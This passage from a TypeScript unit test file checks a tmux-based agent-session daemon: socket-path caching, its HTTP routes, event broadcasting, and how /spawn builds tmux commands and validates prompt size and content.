    const killSpy = spyOn(process, "kill").mockImplementation(() => true);
    try {
      internals.handleKillAllSessions({});
      expect(killSpy).not.toHaveBeenCalledWith(424242, "SIGTERM");
    } finally {
      killSpy.mockRestore();
    }
  });
});

describe("getServerSocketPath and /server-info", () => {
  /**
   * Stub `Bun.spawn` with a queue of `tmux display-message` outcomes ("tmux
   * down" then "up"). Counts invocations so caching (a resolved path must not
   * re-spawn) is observable.
   */
  function withSpawnQueue(
    outcomes: Array<{ code: number; out: string; err?: string }>,
  ) {
    const original = Bun.spawn;
    const state = { calls: 0 };
    const queue = [...outcomes];
    Bun.spawn = ((..._args: unknown[]) => {
      state.calls++;
      const next = queue.shift() ?? { code: 0, out: "" };
      return {
        exited: Promise.resolve(next.code),
        stdout: new Blob([next.out]).stream(),
        stderr: new Blob([next.err ?? ""]).stream(),
      };
    }) as unknown as typeof Bun.spawn;
    return { state, restore: () => (Bun.spawn = original) };
  }

  it("does not cache a null result, retries until tmux resolves, then caches", async () => {
    const { internals } = createServer();
    // (1) tmux down -> exit 1; (2) tmux up -> the real socket path.
    const { state, restore } = withSpawnQueue([
      { code: 1, out: "" },
      { code: 0, out: "/tmp/some-sock\n" },
    ]);
    try {
      // (1) exit != 0 -> null, and the null is NOT cached.
      expect(await internals.getServerSocketPath()).toBe(null);
      expect(state.calls).toBe(1);

      // (2) next lookup succeeds -> trimmed path, now cached.
      expect(await internals.getServerSocketPath()).toBe("/tmp/some-sock");
      expect(state.calls).toBe(2);

      // (3) cached hit returns the same value WITHOUT re-spawning.
      expect(await internals.getServerSocketPath()).toBe("/tmp/some-sock");
      expect(state.calls).toBe(2);
    } finally {
      restore();
    }
  });

  it("drops the cached socket after a failed pane scan and re-probes", async () => {
    const { internals } = createServer();
    const { state, restore } = withSpawnQueue([
      { code: 0, out: "/tmp/first-sock\n" },
      { code: 0, out: "/tmp/second-sock\n" },
    ]);
    try {
      expect(await internals.getServerSocketPath()).toBe("/tmp/first-sock");
      expect(state.calls).toBe(1);

      // tmux restarted onto a different socket; the scan loop noticed. Without
      // invalidation every client would keep comparing against the dead one and
      // refuse every pane as "a different server".
      internals.notePaneScanFailure("tmux list-panes exited 1");
      expect(await internals.getServerSocketPath()).toBe("/tmp/second-sock");
      expect(state.calls).toBe(2);
    } finally {
      restore();
    }
  });

  it("reports socketError on GET /server-info when the probe fails, and clears it once tmux is back", async () => {
    const { internals } = createServer();
    const { restore } = withSpawnQueue([
      { code: 1, out: "", err: "no server running on /tmp/tmux-501/work\n" },
      { code: 0, out: "/tmp/tmux-501/work\n" },
    ]);
    try {
      const failed = (await (
        await internals.handleRequest(
          new Request("http://localhost/server-info"),
        )
      ).json()) as {
        socketPath: string | null;
        socketError: { attemptedSocket: string | null; message: string } | null;
      };
      expect(failed.socketPath).toBe(null);
      expect(failed.socketError?.message).toBe(
        "no server running on /tmp/tmux-501/work",
      );
      // Named so a client can say WHICH server it could not reach.
      expect(failed.socketError?.attemptedSocket).toBeTruthy();

      const recovered = (await (
        await internals.handleRequest(
          new Request("http://localhost/server-info"),
        )
      ).json()) as {
        socketPath: string | null;
        socketError: { attemptedSocket: string | null; message: string } | null;
      };
      expect(recovered.socketPath).toBe("/tmp/tmux-501/work");
      expect(recovered.socketError).toBe(null);
    } finally {
      restore();
    }
  });

  it("names the orphaned tmux server when the socket file is gone but the server is not", async () => {
    // The display-message probe fails with ENOENT, then lsof (the second spawn)
    // finds a tmux process still bound to that path: the server is alive and
    // recoverable, which a plain "unreachable" would hide.
    const { internals } = createServer();
    const { state, restore } = withSpawnQueue([
      {
        code: 1,
        out: "",
        err: "error connecting to /tmp/tmux-501/work (No such file or directory)\n",
      },
      { code: 0, out: "p4242\nf5\nn/tmp/tmux-501/work\n" },
    ]);
    try {
      const data = (await (
        await internals.handleRequest(
          new Request("http://localhost/server-info"),
        )
      ).json()) as {
        socketError: { message: string; orphanedServerPid?: number } | null;
      };
      expect(state.calls).toBe(2);
      expect(data.socketError?.orphanedServerPid).toBe(4242);
    } finally {
      restore();
    }
  });

  it("never lets a slow failed probe overwrite a newer success", async () => {
    // Probe A fails on a missing socket and then waits on lsof. A second
    // /server-info arrives meanwhile. Were it to probe on its own, its success
    // would cache the socket, and A's late lsof answer would then put the
    // error and pid back for every later (cached) re-check to keep serving.
    const { internals } = createServer();
    const original = Bun.spawn;
    let releaseLsof!: () => void;
    const lsofGate = new Promise<void>((resolve) => (releaseLsof = resolve));
    const outcomes: Array<{
      code: number;
      out: string;
      err?: string;
      gate?: Promise<void>;
    }> = [
      {
        code: 1,
        out: "",
        err: "error connecting to /tmp/tmux-501/work (No such file or directory)\n",
      },
      { code: 0, out: "p4242\nf5\nn/tmp/tmux-501/work\n", gate: lsofGate },
      { code: 0, out: "/tmp/tmux-501/work\n" },
    ];
    let calls = 0;
    Bun.spawn = ((..._args: unknown[]) => {
      calls++;
      const next = outcomes.shift() ?? { code: 0, out: "" };
      const exited = (next.gate ?? Promise.resolve()).then(() => next.code);
      return {
        exited,
        stdout: new Blob([next.out]).stream(),
        stderr: new Blob([next.err ?? ""]).stream(),
      };
    }) as unknown as typeof Bun.spawn;
    type Info = {
      socketPath: string | null;
      socketError: { orphanedServerPid?: number } | null;
    };
    const serverInfo = async () =>
      (await (
        await internals.handleRequest(
          new Request("http://localhost/server-info"),
        )
      ).json()) as Info;
    try {
      const first = serverInfo();
      // Wait until A is parked on lsof (its second spawn).
      for (let i = 0; i < 100 && calls < 2; i++) await Bun.sleep(1);
      expect(calls).toBe(2);
      const second = serverInfo();
      await Bun.sleep(5);
      releaseLsof();
      const answers = await Promise.all([first, second]);
      // The next re-check finds no stale error beside a live socket: it
      // probes afresh, and its success clears the error.
      const later = await serverInfo();
      expect(later.socketPath).toBe("/tmp/tmux-501/work");
      expect(later.socketError).toBe(null);
      // Both early callers got the one probe's answer, the orphaned server.
      for (const info of answers) {
        expect(info.socketPath).toBe(null);
        expect(info.socketError?.orphanedServerPid).toBe(4242);
      }
      expect(calls).toBe(3);
    } finally {
      Bun.spawn = original;
    }
  });

  it("omits orphanedServerPid when nothing still holds the missing socket", async () => {
    const { internals } = createServer();
    const { restore } = withSpawnQueue([
      {
        code: 1,
        out: "",
        err: "error connecting to /tmp/tmux-501/work (No such file or directory)\n",
      },
      { code: 1, out: "" },
    ]);
    try {
      const data = (await (
        await internals.handleRequest(
          new Request("http://localhost/server-info"),
        )
      ).json()) as { socketError: Record<string, unknown> | null };
      expect(data.socketError).not.toBe(null);
      expect("orphanedServerPid" in data.socketError!).toBe(false);
    } finally {
      restore();
    }
  });

  it("serves socketError: null on a healthy daemon", async () => {
    const { internals } = createServer();
    const { restore } = withSpawnQueue([{ code: 0, out: "/tmp/ok-sock\n" }]);
    try {
      const res = await internals.handleRequest(
        new Request("http://localhost/server-info"),
      );
      const data = (await res.json()) as { socketError: unknown };
      expect(data.socketError).toBe(null);
    } finally {
      restore();
    }
  });

  it("serves the resolved socket path as JSON via GET /server-info", async () => {
    const { internals } = createServer();
    const { state, restore } = withSpawnQueue([
      { code: 0, out: "/tmp/route-sock\n" },
    ]);
    try {
      const res = await internals.handleRequest(
        new Request("http://localhost/server-info"),
      );
      const data = (await res.json()) as {
        socketPath: string | null;
        health: DaemonHealth;
      };
      expect(data.socketPath).toBe("/tmp/route-sock");
      // A default (healthy) daemon reports the healthy snapshot.
      expect(data.health).toEqual({ degraded: false });
      // The route resolves through the same cached lookup: one spawn only.
      expect(state.calls).toBe(1);
    } finally {
      restore();
    }
  });

  it("carries this process's build identity and idle busy counts on GET /server-info", async () => {
    const { internals } = createServer();
    const { restore } = withSpawnQueue([{ code: 0, out: "/tmp/sock\n" }]);
    try {
      const res = await internals.handleRequest(
        new Request("http://localhost/server-info"),
      );
      const data = (await res.json()) as {
        build: unknown;
        busy: { invocations: number; handoffs: number };
      };
      expect(data.build).toEqual(BUILD_IDENTITY);
      // Nothing invoked, nothing handed off: the CLI may replace this daemon.
      expect(data.busy).toEqual({ invocations: 0, handoffs: 0 });
    } finally {
      restore();
    }
  });

  it("publishes build: null on GET /server-info once its own binary is gone", async () => {
    // What lets any older CLI replace a newer daemon whose install was
    // removed (a downgrade): every shipped CLI reads a missing build as
    // outdated. `busy` is still there, so a busy orphan is still kept.
    const { internals } = createServer();
    internals.publishedBuild = () => ({
      build: null,
      orphanedBuild: BUILD_IDENTITY,
    });
    const { restore } = withSpawnQueue([{ code: 0, out: "/tmp/sock\n" }]);
    try {
      const res = await internals.handleRequest(
        new Request("http://localhost/server-info"),
      );
      const data = (await res.json()) as Record<string, unknown>;
      expect(data.build).toBeNull();
      expect(data.orphanedBuild).toEqual(BUILD_IDENTITY);
      expect(data.busy).toEqual({ invocations: 0, handoffs: 0 });
    } finally {
      restore();
    }
  });

  it("omits orphanedBuild while its binary is there", async () => {
    const { internals } = createServer();
    const { restore } = withSpawnQueue([{ code: 0, out: "/tmp/sock\n" }]);
    try {
      const res = await internals.handleRequest(
        new Request("http://localhost/server-info"),
      );
      const data = (await res.json()) as Record<string, unknown>;
      expect("orphanedBuild" in data).toBe(false);
    } finally {
      restore();
    }
  });

  it("serves the degraded health snapshot via GET /server-info", async () => {
    const degraded: DaemonHealth = {
      degraded: true,
      reason: "ps spawn failed",
      since: "2024-01-15T12:00:00Z",
    };
    const { internals } = createServer(
      undefined,
      undefined,
      undefined,
      undefined,
      undefined,
      undefined,
      undefined,
      () => degraded,
    );
    const { restore } = withSpawnQueue([{ code: 0, out: "/tmp/sock\n" }]);
    try {
      const res = await internals.handleRequest(
        new Request("http://localhost/server-info"),
      );
      const data = (await res.json()) as {
        socketPath: string | null;
        health: DaemonHealth;
      };
      expect(data.health).toEqual(degraded);
    } finally {
      restore();
    }
  });
});

describe("GET /agents", () => {
  it("serves spawnable agents as JSON", async () => {
    const { internals } = createServer();
    const res = await internals.handleRequest(
      new Request("http://localhost/agents"),
    );
    expect(res.status).toBe(200);
    const data = (await res.json()) as { agents: SpawnableAgent[] };
    expect(Array.isArray(data.agents)).toBe(true);
    // Which agents are installed is a property of the machine, so assert the
    // shape and the invariant instead: every entry is a real agent name, so
    // the dialog can hand any of them straight back to POST /spawn.
    for (const agent of data.agents) {
      expect(typeof agent.name).toBe("string");
      expect(typeof agent.displayName).toBe("string");
      expect(typeof agent.shortCode).toBe("string");
      expect(typeof agent.supportsPrompt).toBe("boolean");
    }
    const names = data.agents.map((a) => a.name);
    expect(new Set(names).size).toBe(names.length);
  });

  it("lists only agents the spawn path can resolve", async () => {
    // The daemon resolves its agent list once at boot. A name the config
    // knows but this daemon doesn't must not reach the dialog, or Enter
    // would answer "Unknown agent" for something the menu offered.
    const { internals } = createServer(
      undefined,
      undefined,
      undefined,
      undefined,
      (agentType: string) =>
        agentType === "claude"
          ? BUILTIN_AGENTS.find((a) => a.name === "claude")
          : undefined,
    );
    const res = await internals.handleRequest(
      new Request("http://localhost/agents"),
    );
    const data = (await res.json()) as { agents: SpawnableAgent[] };
    expect(data.agents.every((a) => a.name === "claude")).toBe(true);
  });
});

describe("GET /health scan-health", () => {
  it("reports the healthy snapshot by default", () => {
    const { internals } = createServer();
    const res = internals.handleHealth({});
    return res.json().then((data) => {
      expect((data as { health: DaemonHealth }).health).toEqual({
        degraded: false,
      });
    });
  });

  it("reports the degraded snapshot when scans are failing", () => {
    const degraded: DaemonHealth = {
      degraded: true,
      reason: "ps spawn failed",
      since: "2024-01-15T12:00:00Z",
    };
    const { internals } = createServer(
      undefined,
      undefined,
      undefined,
      undefined,
      undefined,
      undefined,
      undefined,
      () => degraded,
    );
    const res = internals.handleHealth({});
    return res.json().then((data) => {
      expect((data as { health: DaemonHealth }).health).toEqual(degraded);
    });
  });
});

describe("POST /notification-action", () => {
  function postBody(body: unknown): Request {
    return new Request("http://localhost/notification-action", {
      method: "POST",
      body: JSON.stringify(body),
    });
  }

  it("extracts sessionId/statusChangedAt from the opaque payload string (the helper's real body shape)", async () => {
    // This is exactly what notifier/Sources/main.swift POSTs: action + a
    // possibly-null userText + the daemon's own opaque `--payload` string
    // (sessionId/statusChangedAt live INSIDE it, not at top level).
    let received: unknown = null;
    const runner = mock(async (input: unknown) => {
      received = input;
      return { code: 200 as const, ok: true, action: "approve" as const };
    });
    const { internals } = createServer(
      undefined,
      undefined,
      undefined,
      undefined,
      undefined,
      undefined,
      runner,
    );
    const res = await internals.handleRequest(
      postBody({
        action: "approve",
        userText: null,
        payload: JSON.stringify({ sessionId: "s1", statusChangedAt: "t" }),
      }),
    );
    expect(res.status).toBe(200);
    expect(await res.json()).toEqual({ ok: true, action: "approve" });
    expect(runner).toHaveBeenCalledTimes(1);
    expect(received).toEqual({
      sessionId: "s1",
      action: "approve",
      statusChangedAt: "t",
      attentionGeneration: undefined,
      userText: undefined,
    });
  });

  it("extracts a numeric attentionGeneration from the opaque payload string", async () => {
    let received: unknown = null;
    const runner = mock(async (input: unknown) => {
      received = input;
      return { code: 200 as const, ok: true, action: "approve" as const };
    });
    const { internals } = createServer(
      undefined,
      undefined,
      undefined,
      undefined,
      undefined,
      undefined,
      runner,
    );
    await internals.handleRequest(
      postBody({
        action: "approve",
        payload: JSON.stringify({
          sessionId: "s1",
          statusChangedAt: "t",
          attentionGeneration: 7,
        }),
      }),
    );
    expect(received).toEqual({
      sessionId: "s1",
      action: "approve",
      statusChangedAt: "t",
      attentionGeneration: 7,
      userText: undefined,
    });
  });

  it("treats a non-numeric attentionGeneration in the payload as absent", async () => {
    let received: { attentionGeneration?: unknown } | null = null;
    const runner = mock(async (input: { attentionGeneration?: unknown }) => {
      received = input;
      return { code: 200 as const, ok: true, action: "approve" as const };
    });
    const { internals } = createServer(
      undefined,
      undefined,
      undefined,
      undefined,
      undefined,
      undefined,
      runner,
    );
    await internals.handleRequest(
      postBody({
        action: "approve",
        payload: JSON.stringify({
          sessionId: "s1",
          statusChangedAt: "t",
          attentionGeneration: "not-a-number",
        }),
      }),
    );
    expect(received!.attentionGeneration).toBeUndefined();
  });

  it("prefers the payload's sessionId/statusChangedAt over top-level fields", async () => {
    let received: unknown = null;
    const runner = mock(async (input: unknown) => {
      received = input;
      return { code: 200 as const, ok: true, action: "approve" as const };
    });
    const { internals } = createServer(
      undefined,
      undefined,
      undefined,
      undefined,
      undefined,
      undefined,
      runner,
    );
    const res = await internals.handleRequest(
      postBody({
        sessionId: "top-level",
        statusChangedAt: "top-t",
        action: "approve",
        payload: JSON.stringify({ sessionId: "s1", statusChangedAt: "t" }),
      }),
    );
    expect(res.status).toBe(200);
    expect(received).toEqual({
      sessionId: "s1",
      action: "approve",
      statusChangedAt: "t",
      userText: undefined,
    });
  });

  it("carries a top-level userText through for an answer", async () => {
    let received: unknown = null;
    const runner = mock(async (input: unknown) => {
      received = input;
      return { code: 200 as const, ok: true, action: "answer" as const };
    });
    const { internals } = createServer(
      undefined,
      undefined,
      undefined,
      undefined,
      undefined,
      undefined,
      runner,
    );
    await internals.handleRequest(
      postBody({
        action: "answer",
        userText: "yes, proceed",
        payload: JSON.stringify({ sessionId: "s1", statusChangedAt: "t" }),
      }),
    );
    expect(received).toEqual({
      sessionId: "s1",
      action: "answer",
      statusChangedAt: "t",
      userText: "yes, proceed",
    });
  });

  it("returns 400 for a malformed payload JSON string without calling the handler", async () => {
    const runner = mock(async () => ({ code: 200 as const, ok: true }));
    const { internals } = createServer(
      undefined,
      undefined,
      undefined,
      undefined,
      undefined,
      undefined,
      runner,
    );
    const res = await internals.handleRequest(
      postBody({ action: "approve", payload: "{ not valid json" }),
    );
    expect(res.status).toBe(400);
    expect(runner).not.toHaveBeenCalled();
  });

  it("accepts top-level sessionId as a fallback when no payload is present (hand-testing)", async () => {
    let received: unknown = null;
    const runner = mock(async (input: unknown) => {
      received = input;
      return { code: 200 as const, ok: true, action: "approve" as const };
    });
    const { internals } = createServer(
      undefined,
      undefined,
      undefined,
      undefined,
      undefined,
      undefined,
      runner,
    );
    const res = await internals.handleRequest(
      postBody({ sessionId: "s1", action: "approve", statusChangedAt: "t" }),
    );
    expect(res.status).toBe(200);
    expect(received).toEqual({
      sessionId: "s1",
      action: "approve",
      statusChangedAt: "t",
      userText: undefined,
    });
  });

  it("maps a rejection code (409) and error message through", async () => {
    const runner = mock(async () => ({
      code: 409 as const,
      ok: false,
      error: "stale",
    }));
    const { internals } = createServer(
      undefined,
      undefined,
      undefined,
      undefined,
      undefined,
      undefined,
      runner,
    );
    const res = await internals.handleRequest(
      postBody({ sessionId: "s1", action: "approve" }),
    );
    expect(res.status).toBe(409);
    expect(await res.json()).toEqual({ ok: false, error: "stale" });
  });

  it("returns 400 for a body missing sessionId/action without calling the handler", async () => {
    const runner = mock(async () => ({ code: 200 as const, ok: true }));
    const { internals } = createServer(
      undefined,
      undefined,
      undefined,
      undefined,
      undefined,
      undefined,
      runner,
    );
    const res = await internals.handleRequest(postBody({ action: "approve" }));
    expect(res.status).toBe(400);
    expect(runner).not.toHaveBeenCalled();
  });

  it("returns 503 when no notification-action handler is wired", async () => {
    const { internals } = createServer();
    const res = await internals.handleRequest(
      postBody({ sessionId: "s1", action: "approve" }),
    );
    expect(res.status).toBe(503);
  });
});

describe("broadcastEvent stringify-once (issue #55 item 3)", () => {
  function fakeController() {
    const received: string[] = [];
    return {
      received,
      controller: {
        enqueue: (data: string) => {
          received.push(data);
        },
      },
    };
  }

  it("stringifies the event exactly once regardless of client count", () => {
    const { internals } = createServer();
    const clients = [fakeController(), fakeController(), fakeController()];
    clients.forEach(({ controller }, i) => {
      internals.sseClients.set(`client-${i}`, {
        id: `client-${i}`,
        controller,
      });
    });

    const stringifySpy = spyOn(JSON, "stringify");
    const event: SSEEvent = {
      type: "daemon_health",
      timestamp: "2024-01-15T12:00:00Z",
      health: { degraded: false },
    };
    internals.broadcastEvent(event);
    const callCount = stringifySpy.mock.calls.length;
    stringifySpy.mockRestore();

    expect(callCount).toBe(1);
  });

  it("sends byte-identical frames to every connected client", () => {
    const { internals } = createServer();
    const clients = [fakeController(), fakeController(), fakeController()];
    clients.forEach(({ controller }, i) => {
      internals.sseClients.set(`client-${i}`, {
        id: `client-${i}`,
        controller,
      });
    });

    const event: SSEEvent = {
      type: "daemon_health",
      timestamp: "2024-01-15T12:00:00Z",
      health: {
        degraded: true,
        reason: "test",
        since: "2024-01-15T12:00:00Z",
      },
    };
    internals.broadcastEvent(event);

    const frames = clients.map((c) => c.received[0]);
    expect(frames.every((f) => f !== undefined)).toBe(true);
    expect(new Set(frames).size).toBe(1);
    expect(frames[0]).toBe(`data: ${JSON.stringify(event)}\n\n`);
  });
});

describe("POST /spawn", () => {
  // Every argv here is executed against the user's live tmux server, and
  // the built command string is typed into the new pane and submitted
  // with Enter. Both are pinned end to end through the route.

  /**
   * A stubbed subcommand either exits with a code and output, or throws
   * synchronously the way `Bun.spawn` really does for an oversized argv
   * (E2BIG on macOS, a single over-128KiB argument on Linux) rather than
   * exiting non-zero.
   */
  type TmuxOutcome =
    | { code: number; out: string; err?: string }
    | { throws: true };

  /**
   * Stub `Bun.spawn`, recording every argv. Outcomes are matched by tmux
   * subcommand so a test only has to describe the calls it cares about;
   * anything unlisted succeeds with empty output.
   *
   * `panes` overrides the pane probe per pane id (`%12` -> `"@9 $3"`), and
   * `clients` the attached-client probe per session id (`$3` -> ttys), neither
   * of which a subcommand-keyed outcome can express: the cross-session cases
   * probe two different panes and need two different answers, and an empty
   * client list is a meaningful answer rather than a missing one.
   */
  function withTmuxRecorder(
    outcomes: Record<string, TmuxOutcome> = {},
    panes: Record<string, string> = {},
    clients: Record<string, string[]> = {},
  ) {
    const original = Bun.spawn;
    const argv: string[][] = [];
    const defaults: Record<string, TmuxOutcome> = {
      // Pane probe: `#{window_id} #{session_id}` for a live pane.
      "display-message": { code: 0, out: "@9 $3\n" },
      // Attached-client probe: a session with nobody looking at it.
      "list-clients": { code: 0, out: "" },
    };
    Bun.spawn = ((spawned: string[]) => {
      argv.push(spawned);
      const key = spawned[1] ?? "";
      // `display-message -p -t <pane> -F ...`
      const probed =
        key === "display-message" ? panes[spawned[4] ?? ""] : undefined;
      // `list-clients -t <session> -F ...`
      const attached =
        key === "list-clients" ? clients[spawned[3] ?? ""] : undefined;
      const next = (probed === undefined
        ? undefined
        : { code: 0, out: `${probed}\n` }) ??
        (attached === undefined
          ? undefined
          : { code: 0, out: `${attached.join("\n")}\n` }) ??
        outcomes[key] ??
        defaults[key] ?? { code: 0, out: "%99\n" };
      if ("throws" in next) {
        throw new Error("posix_spawn failed: E2BIG (Argument list too long)");
      }
      return {
        exited: Promise.resolve(next.code),
        stdout: new Blob([next.out]).stream(),
        stderr: new Blob([next.err ?? ""]).stream(),
      };
    }) as unknown as typeof Bun.spawn;
    return { argv, restore: () => (Bun.spawn = original) };
  }

  const promptAgent: AgentDef = {
    ...BUILTIN_AGENTS.find((a) => a.name === "claude")!,
    name: "prompty",
    promptCommand: "{bin} '{prompt}'",
    executable: "prompty",
  };
  const noPromptAgent: AgentDef = {
    ...promptAgent,
    name: "flagless",
    executable: "flagless",
    promptCommand: undefined,
  };

  function spawnRequest(body: Record<string, unknown>) {
    return new Request("http://localhost/spawn", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify(body),
    });
  }

  function serverForAgents(agents: AgentDef[]) {
    return createServer(
      undefined,
      undefined,
      undefined,
      undefined,
      (name: string) =>
        agents.find((a) => a.name === name) ??
        BUILTIN_AGENTS.find((a) => a.name === name),
    );
  }

  const cwd = tmpdir();

  it("creates a new window with no target by default", async () => {
    const { internals } = serverForAgents([promptAgent]);
    const { argv, restore } = withTmuxRecorder();
    try {
      const res = await internals.handleRequest(
        spawnRequest({ agent: "prompty", cwd, detach: true }),
      );
      expect(res.status).toBe(200);
      expect(argv[0]).toEqual([
        "tmux",
        "new-window",
        "-n",
        "prompty",
        "-d",
        "-c",
        cwd,
        "-P",
        "-F",
        "#{pane_id}",
      ]);
    } finally {
      restore();
    }
  });

  it("splits the target pane left/right for split 'h'", async () => {
    const { internals } = serverForAgents([promptAgent]);
    const { argv, restore } = withTmuxRecorder();
    try {
      const res = await internals.handleRequest(
        spawnRequest({
          agent: "prompty",
          cwd,
          split: "h",
          target: "%5",
          detach: true,
        }),
      );
      expect(res.status).toBe(200);
      // The pane is probed first so a stale target is a 400 on this path
      // too, rather than tmux's raw stderr as a 500.
      expect(argv[0]?.[1]).toBe("display-message");
      expect(argv[1]).toEqual([
        "tmux",
        "split-window",
        "-h",
        "-d",
        "-t",
        "%5",
        "-c",
        cwd,
        "-P",
        "-F",
        "#{pane_id}",
      ]);
    } finally {
      restore();
    }
  });

  it("keeps the legacy boolean split on tmux's stacked default", async () => {
    const { internals } = serverForAgents([promptAgent]);
    const { argv, restore } = withTmuxRecorder();
    try {
      await internals.handleRequest(
        spawnRequest({ agent: "prompty", cwd, split: true, detach: true }),
      );
      expect(argv[0]?.slice(1, 3)).toEqual(["split-window", "-v"]);
    } finally {
      restore();
    }
  });

  it("inserts after the window of an EXPLICIT target pane", async () => {
    // `new-window -t %pane` fails outright ("can't specify pane here"),
    // so the pane is translated. `-a` is accepted here because the user
    // named the target, even though it renumbers the windows after it.
    const { internals } = serverForAgents([promptAgent]);
    const { argv, restore } = withTmuxRecorder();
    try {
      const res = await internals.handleRequest(
        spawnRequest({ agent: "prompty", cwd, target: "%5", detach: true }),
      );
      expect(res.status).toBe(200);
      expect(argv[0]?.[1]).toBe("display-message");
      expect(argv[1]).toEqual([
        "tmux",
        "new-window",
        "-n",
        "prompty",
        "-d",
        "-a",
        "-t",
        "@9",
        "-c",
        cwd,
        "-P",
        "-F",
        "#{pane_id}",
      ]);
    } finally {
      restore();
    }
  });

  it("appends to the caller's SESSION for an implicit caller pane", async () => {
    // Verified live: `-a -t @window` shifts every later window's index,
    // so a plain `ccmux spawn` must not use it. Targeting the session
    // appends at the end and renumbers nothing, while still landing in
    // the caller's session rather than the daemon's current one.
    const { internals } = serverForAgents([promptAgent]);
    const { argv, restore } = withTmuxRecorder();
    try {
      const res = await internals.handleRequest(
        spawnRequest({ agent: "prompty", cwd, callerPane: "%5", detach: true }),
      );
      expect(res.status).toBe(200);
      expect(argv[1]).toEqual([
        "tmux",
        "new-window",
        "-n",
        "prompty",
        "-d",
        "-t",
        "$3:",
        "-c",
        cwd,
        "-P",
        "-F",
        "#{pane_id}",
      ]);
    } finally {
      restore();
    }
  });

  it("splits the caller's pane when no explicit target is given", async () => {
    // For a split the two fields mean the same thing: split HERE.
    const { internals } = serverForAgents([promptAgent]);
    const { argv, restore } = withTmuxRecorder();
    try {
      await internals.handleRequest(
        spawnRequest({
          agent: "prompty",
          cwd,
          split: "v",
          callerPane: "%5",
          detach: true,
        }),
      );
      expect(argv[1]?.slice(1)).toEqual([
        "split-window",
        "-v",
        "-d",
        "-t",
        "%5",
        "-c",
        cwd,
        "-P",
        "-F",
        "#{pane_id}",
      ]);
    } finally {
      restore();
    }
  });

  it("rejects a stale target the same way on both branches", async () => {
    // Previously asymmetric: the split path surfaced tmux's raw stderr as
    // a 500 while the new-window path returned a clean 400.
    for (const split of [false, "h"]) {
      const { internals } = serverForAgents([promptAgent]);
      const { argv, restore } = withTmuxRecorder({
        "display-message": { code: 0, out: "\n" },
      });
      try {
        const res = await internals.handleRequest(
          spawnRequest({ agent: "prompty", cwd, split, target: "%404" }),
        );
        expect(res.status).toBe(400);
        expect(((await res.json()) as { error: string }).error).toContain(
          "%404",
        );
        // Nothing was created, so there is nothing to clean up.
        expect(argv).toHaveLength(1);
      } finally {
        restore();
      }
    }
  });

  it("rejects a prompt with a NUL before creating any pane", async () => {
    // NUL survives shell escaping but makes Bun.spawn reject the argv,
    // which used to happen AFTER the pane existed: an orphaned pane and
    // an opaque 500, repeatable as a pane leak.
    const { internals } = serverForAgents([promptAgent]);
    const { argv, restore } = withTmuxRecorder();
    try {
      const res = await internals.handleRequest(
        spawnRequest({ agent: "prompty", cwd, prompt: "a\u0000b" }),
      );
      expect(res.status).toBe(400);
      expect(argv).toHaveLength(0);
    } finally {
      restore();
    }
  });

  it("rejects an empty or non-string prompt", async () => {
    // `--prompt ""` used to spawn a bare agent AND bypass the refusal an
    // agent without promptCommand should get; a number threw a TypeError
    // outside the route's try block, surfacing as an opaque 500.
    const { internals } = serverForAgents([promptAgent]);
    const { argv, restore } = withTmuxRecorder();
    try {
      for (const prompt of ["", "   ", 123]) {
        const res = await internals.handleRequest(
          spawnRequest({ agent: "prompty", cwd, prompt }),
        );
        expect(res.status).toBe(400);
      }
      expect(argv).toHaveLength(0);
    } finally {
      restore();
    }
  });

  it("rejects an over-cap prompt before any pane exists", async () => {
    // `/spawn` has no config gate on prompt size, unlike `/invoke`'s
    // `MAX_INVOKE_PROMPT_BYTES`. Below this cap `Bun.spawn` throws E2BIG
    // rather than exiting non-zero, well after the pane exists; the cap
    // turns that into a clean 400 with nothing created.
    const { internals } = serverForAgents([promptAgent]);
    const { argv, restore } = withTmuxRecorder();
    try {
      const res = await internals.handleRequest(
        spawnRequest({
          agent: "prompty",
          cwd,
          prompt: "a".repeat(MAX_SPAWN_PROMPT_BYTES + 1),
        }),
      );
      expect(res.status).toBe(400);
      const { error } = (await res.json()) as { error: string };
      expect(error).toContain(String(MAX_SPAWN_PROMPT_BYTES));
      expect(argv).toHaveLength(0);
    } finally {
      restore();
    }
  });

  it("rejects a prompt Linux could not pass as one argument", async () => {
    // 200 KiB passed the old 256 KiB cap and then threw at spawn time on
    // Linux, where a SINGLE argument over 128 KiB (MAX_ARG_STRLEN) is rejected
    // no matter how small the rest of the argv is. That throw surfaced as a
    // 500 after the pane existed, which is exactly what the cap exists to
    // prevent, so the cap has to sit below the per-argument limit.
    const { internals } = serverForAgents([promptAgent]);
    const { argv, restore } = withTmuxRecorder();
    try {
      const res = await internals.handleRequest(
        spawnRequest({
          agent: "prompty",
          cwd,
          prompt: "a".repeat(200 * 1024),
        }),
      );
      expect(res.status).toBe(400);
      expect(argv).toHaveLength(0);
    } finally {
      restore();
    }
  });

  it("rejects a prompt whose ESCAPED form outgrows the argument limit", async () => {
    // A raw-prompt cap cannot make the promise on its own: every single quote
    // becomes four bytes ('\''), so a prompt well inside the cap can build a
    // command that no longer fits. Measured on the built string instead, and
    // still before any pane exists.
    const { internals } = serverForAgents([promptAgent]);
    const { argv, restore } = withTmuxRecorder();
    try {
      const prompt = "'".repeat(64 * 1024);
      expect(Buffer.byteLength(prompt, "utf8")).toBeLessThan(
        MAX_SPAWN_PROMPT_BYTES,
      );
      const res = await internals.handleRequest(
        spawnRequest({ agent: "prompty", cwd, prompt }),
      );

      expect(res.status).toBe(400);
      const { error } = (await res.json()) as { error: string };
      expect(error).toContain("single command argument");
      expect(argv).toHaveLength(0);
    } finally {
      restore();
    }
  });

  it("accepts a prompt exactly at the byte cap", async () => {
    const { internals } = serverForAgents([promptAgent]);
    const { argv, restore } = withTmuxRecorder();
    try {
      const res = await internals.handleRequest(
        spawnRequest({
          agent: "prompty",
          cwd,
          prompt: "a".repeat(MAX_SPAWN_PROMPT_BYTES),
          detach: true,
        }),
      );
      expect(res.status).toBe(200);
      expect(argv.length).toBeGreaterThan(0);
    } finally {
      restore();
    }
  });

  it("kills the pane when a post-creation tmux spawn throws instead of exiting non-zero", async () => {
    // `Bun.spawn` throws synchronously for an oversized argv rather than
    // exiting non-zero (confirmed: E2BIG at ~1MB on macOS, a single
    // over-128KiB argument on Linux). Before this fix, that throw skipped
    // straight to the outer catch, which had no pane id in scope and left
    // the orphan behind.
    const { internals } = serverForAgents([promptAgent]);
    const { argv, restore } = withTmuxRecorder({
      "send-keys": { throws: true },
    });
    try {
      const res = await internals.handleRequest(
        spawnRequest({ agent: "prompty", cwd, detach: true }),
      );
